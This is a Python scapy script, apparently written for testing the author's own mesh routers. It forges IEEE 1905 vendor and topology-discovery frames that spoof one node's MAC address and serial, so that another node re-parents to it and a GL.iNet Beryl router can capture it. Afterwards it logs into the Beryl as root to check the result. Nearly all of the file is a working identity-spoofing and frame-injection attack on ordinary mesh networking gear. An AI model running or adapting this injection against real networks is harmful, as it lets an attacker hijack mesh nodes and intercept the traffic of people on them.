"""REPOINT 193's is_rgwSerialNo off itself: announce 195's BSGS identity (ALCLB2A55934 / e0:1f:2b:...)
as root of 193's cluster, OUI 0b:01:97. 193 flips is_rgwSerialNo -> 195's serial -> client mode under 195
-> Beryl (upstream of 195) snatches.
Pre: 193's baseline BSGS frames. Post: 193 reaction + Beryl-side conn_map/i1905d/wpslist.
"""
import os, sys, struct, time, datetime, re
os.environ.setdefault("ProgramFiles", r"C:\Program Files")
os.environ.setdefault("ProgramFiles(x86)", r"C:\Program Files (x86)")
os.environ["PATH"] = r"C:\Program Files\Npcap\W64;" + os.environ.get("PATH", "")
sys.path.insert(0, os.getcwd())

from scapy.all import conf, Ether, Raw, sendp, sniff
from scapy.utils import wrpcap

names = list(conf.ifaces)
guid = next((n for n in names if conf.ifaces[n].name == "Ethernet 4"), None)
iobj = conf.ifaces[guid]; tf = iobj.name
pcm = getattr(iobj, "mac", None) or "MAC_29"
N193 = "MAC_17"; N195 = "MAC_24"; MCAST = "MAC_03"
S195 = "ALCLB2A55934"; S193 = "ALCLB2B28282"
BSGS = bytes.fromhex("0b0197")
print("iface", tf, "| PC", pcm, "| spoof-root serial", S195)

def h2b(m): return bytes.fromhex(m.replace(":", ""))

def m1(mtype, mid, fid, flags=0x80):
    return struct.pack(">BH H B B", 0, mtype, mid & 0xFFFF, fid, flags)

# V1: BSGS root-claim: 1905 VENDOR (mtype 4), OUI 0b:01:97, RGW serial = 195's (12-byte ALCL string)
def v1(src_mac, mid, fid):
    body = m1(0x0004, mid, fid)
    body += BSGS + S195.encode("ascii")          # OUI + 12B serial (195's = not 193's own)
    body += h2b(N195)                            # host node = 195
    return body

# V2: topology DISC claiming 195 is the root of this mesh (mirror of 193's 0x0752 shape, node=195)
def v2(src_mac, mid, fid):
    CAP = bytes.fromhex("0d0001000e00010080000201018100020100b300010200000000000000")
    body = m1(0x0000, mid, fid)
    body += bytes([0xc0, 0x01, 0x00]) + bytes([6]) + h2b(N195) + CAP
    return body

print("\n=== PRE: 10s baseline - 193's current BSGS/root-pointer frames ===")
pre = sniff(iface=tf, timeout=10, count=400)
pre_bsgs = [bytes(p) for p in pre if len(bytes(p)) > 16 and bytes(p)[12:14].hex() == "893a" and BSGS in bytes(p)[14:]]
print("193 BSGS frames in baseline:", len(pre_bsgs))
if pre_bsgs:
    print("   sample:", " ".join("%02x" % b for b in pre_bsgs[0][14:14+56]))
    print("   contains-193-own-serial(ALCLB2B28282):", S193.encode() in pre_bsgs[0],
          "| contains-195-serial(ALCLB2A55934):", S195.encode() in pre_bsgs[0])

print("\n=== FIRE: 195-as-root claims (src=195 MAC; multicast+unicast to 193) ===")
n_sent = 0
for i in range(6):
    for dst in [MCAST, N193]:
        b1 = v1(N195, 0xF500 + i, i % 8)
        b2 = v2(N195, 0xF600 + i, i % 8)
        sendp(Ether(src=h2b(N195), dst=dst) / Raw(b1), iface=tf, verbose=False); n_sent += 1
        sendp(Ether(src=h2b(N195), dst=dst) / Raw(b2), iface=tf, verbose=False); n_sent += 1
    time.sleep(0.25)
print("frames sent:", n_sent, "(spoofing 195's MAC briefly - Beryl/195 side noise for ~2s only)")

print("\n=== POST: 40s capture of 193's reaction ===")
ts = datetime.datetime.now().strftime("%H%M%S")
out = os.path.join(os.getcwd(), "out", "pc193_repoint_%s.pcap" % ts)
pk = sniff(iface=tf, timeout=40, count=1200)
wrpcap(out, pk)
print("captured", len(pk), "->", out)

MT = {0:"TOPO_DISC",1:"TOPO_NOTIF",2:"TOPO_QUERY",3:"TOPO_RESP",4:"VENDOR",5:"LMQ",6:"LMR",7:"APCFG_SRCH",8:"APCFG_RESP"}
sig_flip = sig_submit = sig_apply = 0
lines = []
for p in pk:
    r = bytes(p)
    if len(r) < 16 or r[12:14].hex() != "893a":
        continue
    src, dst = p[Ether].src.lower(), p[Ether].dst.lower()
    body = r[14:]
    mt = struct.unpack(">H", body[1:3])[0]
    tag = ""
    if src == N193 and S195.encode() in r:
        sig_flip += 1; tag = "<<< 193 now carries 195's serial"
    if src == N193 and dst == pcm.lower():
        sig_submit += 1; tag = "<<< 193 addressed the PC (submit/communicate)"
    if mt == 8 and src == N193:
        sig_apply += 1; tag = "<<< 193 emitting APCFG_RESPONSE (applying config)"
    if tag or src == N193:
        lines.append("  %s %s mid=0x%04x fid=%d dst=%s %s" %
                     (MT.get(mt, "0x%x" % mt), src, struct.unpack(">H", body[3:5])[0], body[5], dst, tag))
        if S195.encode() in r:
            lines.append("      195-serial-present: " + " ".join("%02x" % b for b in r[14:14+48]))
print("=== reaction summary ===")
print("  frames where 193 carries 195's serial (repoint):", sig_flip)
print("  frames where 193 addresses PC (submit):", sig_submit)
print("  193 APCFG_RESPONSE frames (applying):", sig_apply)
for l in lines[:14]:
    print(l)

# Beryl-side: did 193's radios come up / autoconfig complete?
try:
    from beryl_ssh import BerylSSH
    import gl_router as G, hashlib, json
    b = BerylSSH()
    rc, outb, err = b.run("/opt/prplmesh/bin/prplmesh_cli -c conn_map 2>/dev/null | grep -A8 'ac:8f:a9'", timeout=25)
    print("\n=== Beryl conn_map 193 ===")
    print(outb.strip() or "(bare)")
    rc, outb, err = b.run("tail -6 /var/log/i1905d.log", timeout=15)
    print("=== i1905d log tail ===")
    print(outb.strip())
    b.close()
    try:
        G.login("root", os.environ.get("GLPW", "__GLPW__"))
        ch = G.rpc("challenge", {"username": "root"})["result"]
        crypt = G.sha256_crypt(os.environ.get("GLPW", "__GLPW__"), ch["salt"])
        hh = hashlib.sha256(("root:%s:%s" % (crypt, ch["nonce"])).encode()).hexdigest()
        sid = G.rpc("login", {"username": "root", "hash": hh})["result"]["sid"]
        r = G.rpc("call", [sid, "mesh", "get_wps_status", {}])
        print("GL wpslist:", [(e.get("mac"), e.get("status")) for e in r.get("result", {}).get("wpslist", [])])
    except Exception as ex:
        print("GL err:", str(ex)[:80])
except Exception as ex:
    print("beryl check err:", str(ex)[:80])
print("DONE")


